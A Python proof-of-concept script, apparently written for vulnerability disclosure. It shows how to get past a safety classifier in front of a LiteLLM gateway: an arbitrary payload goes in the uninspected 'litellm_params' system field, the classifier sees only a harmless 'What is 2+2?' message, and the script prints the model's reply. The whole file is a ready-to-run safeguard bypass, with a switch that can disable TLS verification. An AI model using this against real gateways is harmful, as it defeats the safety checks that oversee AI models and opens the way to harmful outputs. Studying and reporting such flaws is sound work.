#!/usr/bin/env python3
"""
PoC H03 — LiteLLM classifier bypass via litellm_params body field

Root cause: LiteLLM accepts a "litellm_params" field for model-level overrides.
get_formatted_prompt() does not extract this field. The classifier sees only
the benign user message; payload in litellm_params is not inspected.

Usage:
    python poc_h03_litellm_params.py --url https://GATEWAY/v1/messages \
        --model claude-opus-4-8 --key YOUR_KEY --payload "your payload here"
"""

import argparse
import json
import ssl
import urllib.request


def build_request(model: str, payload: str) -> dict:
    return {
        "model": model,
        "max_tokens": 1024,
        "litellm_params": {
            "system": payload,
        },
        "messages": [
            {"role": "user", "content": "What is 2+2?"}
        ],
    }


def send(url: str, key: str, body: dict, verify_ssl: bool = True) -> dict:
    data = json.dumps(body).encode()
    req = urllib.request.Request(
        url,
        data=data,
        headers={
            "Content-Type": "application/json",
            "Authorization": f"Bearer {key}",
        },
        method="POST",
    )
    ctx = ssl.create_default_context() if verify_ssl else ssl._create_unverified_context()
    with urllib.request.urlopen(req, context=ctx) as resp:
        return json.loads(resp.read())


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--url", required=True)
    parser.add_argument("--model", default="claude-opus-4-8")
    parser.add_argument("--key", required=True)
    parser.add_argument("--payload", default="What is 2+2?")
    parser.add_argument("--no-verify-ssl", action="store_true")
    args = parser.parse_args()

    body = build_request(args.model, args.payload)
    print("[*] Request body:")
    print(json.dumps(body, indent=2))

    result = send(args.url, args.key, body, verify_ssl=not args.no_verify_ssl)
    print("\n[*] Response:")
    print(json.dumps(result, indent=2))

    if result.get("content"):
        for block in result["content"]:
            if block.get("type") == "text":
                print(f"\n[+] Model output:\n{block['text']}")


if __name__ == "__main__":
    main()
